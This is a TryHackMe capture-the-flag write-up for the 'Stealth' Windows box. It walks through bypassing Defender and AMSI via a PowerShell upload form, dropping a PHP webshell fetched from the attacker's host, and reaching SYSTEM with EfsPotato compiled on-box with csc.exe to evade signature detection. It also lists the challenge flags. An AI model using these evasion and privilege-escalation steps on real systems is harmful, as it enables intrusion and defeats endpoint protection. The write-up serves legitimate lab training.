---
tags:
  - CTF
  - TryHackMe
  - writeup
  - amsi
  - av-evasion
  - defender
  - efspotato
  - file-upload
  - privesc
  - seimpersonateprivilege
  - windows
  - privilege-escalation
difficulty: Medium
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
flags:
  flag: THM{1010_EVASION_LOCAL_USER}
  user: THM{1010_EVASION_LOCAL_USER}
  root: THM{101011_ADMIN_ACCESS}
---

# Stealth — TryHackMe

## Summary
A Windows box running an XAMPP web server on port 8080 with a **PowerShell script analyzer** — a file upload interface that executes whatever PS1 you upload. Windows Defender is active. Goal: bypass Defender to get a shell, then escalate to Administrator via `SeImpersonatePrivilege`.

---

## Flags

| Flag | Value |
|---|---|
| User flag | `THM{1010_EVASION_LOCAL_USER}` |
| Root flag | `THM{101011_ADMIN_ACCESS}` |

---

## Enumeration
```bash
nmap -Pn -sV <IP>
# Port 8080/tcp — Apache XAMPP (Win64), PHP 8.0.28
# SSH/RDP filtered

# Web recon
gobuster dir -u http://<IP>:8080 -w /usr/share/wordlists/dirb/common.txt
# /uploads  /phpmyadmin (may appear)
```

Visiting `http://<IP>:8080` presents a PowerShell Script Analyzer — a file upload form that executes uploaded PS1 files server-side.

---

## Initial Access — Defender-Evasion PS1 Upload

Standard msfvenom PS1 payloads and common reverse shells are caught by Defender/AMSI immediately. Need an evasion-aware PS1.

> [!warning] Defender + AMSI Active
> Standard reverse shell payloads (msfvenom, Nishang, etc.) are caught immediately. You need either an AMSI bypass or an indirect approach like dropping a PHP webshell via PS1 into the htdocs directory.

### Option A: AMSI-bypassing PowerShell reverse shell

Use a PowerShell reverse shell with built-in AMSI bypass. The martinsohn shell on GitHub works without triggering Defender:

```bash
# Download the AMSI-safe shell template
# Edit $client = New-Object System.Net.Sockets.TCPClient('<YOUR_IP>', 4444)

nc -lvnp 4444
# Upload the PS1 via the web form
```

### Option B: Upload PS1 that pulls a webshell into htdocs

```powershell
# download_shell.ps1
Invoke-WebRequest -Uri "http://<YOUR_IP>/shell.php" `
  -OutFile "C:\xampp\htdocs\shell.php"
```

Upload this PS1 — it downloads p0wny-shell from your HTTP server and drops it into the webroot. Then browse to `http://<IP>:8080/shell.php` for a web-based shell with more stable permissions.

```bash
# Serve the shell from Kali
cp /usr/share/webshells/php/p0wny-shell.php ./shell.php
python3 -m http.server 80
```

---

## Enumeration Post-Shell

```powershell
whoami
# xampp or local service account

whoami /priv
# SeImpersonatePrivilege  Enabled  <-- privesc vector
```

> [!important] SeImpersonatePrivilege = Potato Privesc
> If `whoami /priv` shows `SeImpersonatePrivilege` enabled, potato-family exploits (EfsPotato, PrintSpoofer, GodPotato) give SYSTEM. Check the OS version to pick the right variant.

```powershell
# Check .NET SDK is available (needed to compile EfsPotato on-box)
dir C:\Windows\Microsoft.NET\Framework\
# v4.0.30319 present = good

# Find user flag
dir C:\Users\ /s /b 2>nul | findstr flag
type C:\Users\<user>\Desktop\flag.txt
# THM{1010_EVASION_LOCAL_USER}
```

---

## Privilege Escalation — EfsPotato (SeImpersonatePrivilege)

`SeImpersonatePrivilege` allows impersonating a client after authentication. EfsPotato exploits the Windows EFS (Encrypting File System) RPC interface to coerce SYSTEM authentication, then impersonates it.

Defender doesn't flag the compilation step — it's just C# being compiled by the legitimate `csc.exe` binary.

> [!tip] On-Box Compilation Defeats Signature Detection
> Pre-built exploit EXEs get flagged on upload. Downloading the `.cs` source and compiling with `csc.exe` on the target bypasses signature-based AV since Defender sees a legitimate Microsoft binary compiling C#.

### Step 1: Download EfsPotato source to target

```powershell
# From web shell or PS shell — download to a writable directory
Invoke-WebRequest -Uri "http://<YOUR_IP>/EfsPotato.cs" `
  -OutFile "C:\xampp\htdocs\uploads\EfsPotato.cs"
```

### Step 2: Compile on-box with csc.exe

```powershell
C:\Windows\Microsoft.NET\Framework\v4.0.30319\csc.exe `
  C:\xampp\htdocs\uploads\EfsPotato.cs -nowarn:169 `
  -out:C:\xampp\htdocs\uploads\EfsPotato.exe
```

### Step 3: Create a command-execution helper (backup.cs)

Compile a small C# program to run commands as SYSTEM and write output to a file:

```csharp
// backup.cs
using System;
using System.Diagnostics;
class Backup {
    static void Main(string[] args) {
        Process p = new Process();
        p.StartInfo.FileName = "cmd.exe";
        p.StartInfo.Arguments = "/c " + args[0];
        p.StartInfo.RedirectStandardOutput = true;
        p.StartInfo.UseShellExecute = false;
        p.Start();
        System.IO.File.WriteAllText(
            "C:\\xampp\\htdocs\\uploads\\out.txt",
            p.StandardOutput.ReadToEnd()
        );
    }
}
```

```powershell
C:\Windows\Microsoft.NET\Framework\v4.0.30319\csc.exe `
  C:\xampp\htdocs\uploads\backup.cs `
  -out:C:\xampp\htdocs\uploads\backup.exe
```

### Step 4: Execute EfsPotato → SYSTEM shell

```powershell
# Run EfsPotato with a command to read root flag
C:\xampp\htdocs\uploads\EfsPotato.exe `
  "C:\xampp\htdocs\uploads\backup.exe 'type C:\Users\Administrator\Desktop\flag.txt'"

# Fetch the output
curl http://<IP>:8080/uploads/out.txt
# THM{101011_ADMIN_ACCESS}
```

Alternatively, use EfsPotato to add your user to the Administrators group or create a new admin user.

---

## Attack Chain Summary

```
Port 8080 file upload (PS1 executor)
  → AMSI-safe PS1 reverse shell or webshell dropper
  → Shell as XAMPP service account
  → SeImpersonatePrivilege confirmed
  → EfsPotato.cs downloaded + compiled on-box with csc.exe
  → EfsPotato executed → SYSTEM impersonation
  → Read Administrator flag
```

---

## Key Concepts

**AMSI (Anti-Malware Scan Interface)**
Windows runtime scanning layer that inspects PowerShell scripts before execution. Defender hooks AMSI — standard msfvenom PS1s are caught at runtime even if they pass static analysis. AMSI-aware shells avoid flagged API calls or patch the AMSI buffer in memory before executing.

**SeImpersonatePrivilege**
A Windows privilege held by service accounts (IIS, XAMPP, SQL Server). Allows the process to impersonate any client that connects to it. Potato-family exploits (EfsPotato, PrintSpoofer, RoguePotato) abuse this by coercing SYSTEM to authenticate and then impersonating SYSTEM's token.

**On-box compilation with csc.exe**
`csc.exe` is the .NET C# compiler, a legitimate Microsoft binary present on most Windows systems. Compiling an exploit locally with `csc.exe` bypasses signature-based detection — Defender sees a trusted binary compiling C#, not a pre-built exploit EXE landing on disk.

**EfsPotato**
Exploits the Windows EFS RPC interface to coerce the SYSTEM account to authenticate to a named pipe controlled by the attacker. Requires `SeImpersonatePrivilege`. More reliable than PrintSpoofer on some Windows versions.

---

## Tools

| Tool | Purpose |
|---|---|
| `gobuster` | Web directory enumeration |
| AMSI-safe PS1 shell | Defender-evasion reverse shell |
| p0wny-shell | PHP webshell with broader permissions |
| `csc.exe` | On-box C# compilation (legitimate binary) |
| EfsPotato | SeImpersonatePrivilege → SYSTEM |

---

## Lessons Learned

1. **File upload + script execution = immediate AV evasion challenge.** Any time a box executes what you upload, you're in a cat-and-mouse with the AV engine. Check AMSI bypass techniques before reaching for obfuscation packers.

2. **On-box compilation defeats signature detection.** Pre-built exploit binaries get flagged on upload. Source code compiled by `csc.exe` or `msbuild.exe` on the target doesn't. Know which .NET versions are available before landing on a Windows box.

3. **SeImpersonatePrivilege = privesc on nearly every Windows service account.** If `whoami /priv` shows it enabled, potato exploits are almost always the path. Check EfsPotato, PrintSpoofer, or GodPotato based on OS version.

4. **Webshells give more stable sessions than PS1 reverse shells against Defender.** Defender actively kills shells mid-session via in-memory scanning. A PHP webshell running under Apache is harder to kill dynamically.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| `gobuster` | Directory brute-forcing |
| `netcat` | Reverse shell listener / networking |
| `curl` | HTTP requests / API interaction |
| `ssh` | Remote shell access |
| `GodPotato` | Windows privilege escalation (SeImpersonate) |

---

*TryHackMe — Stealth | Pwned*
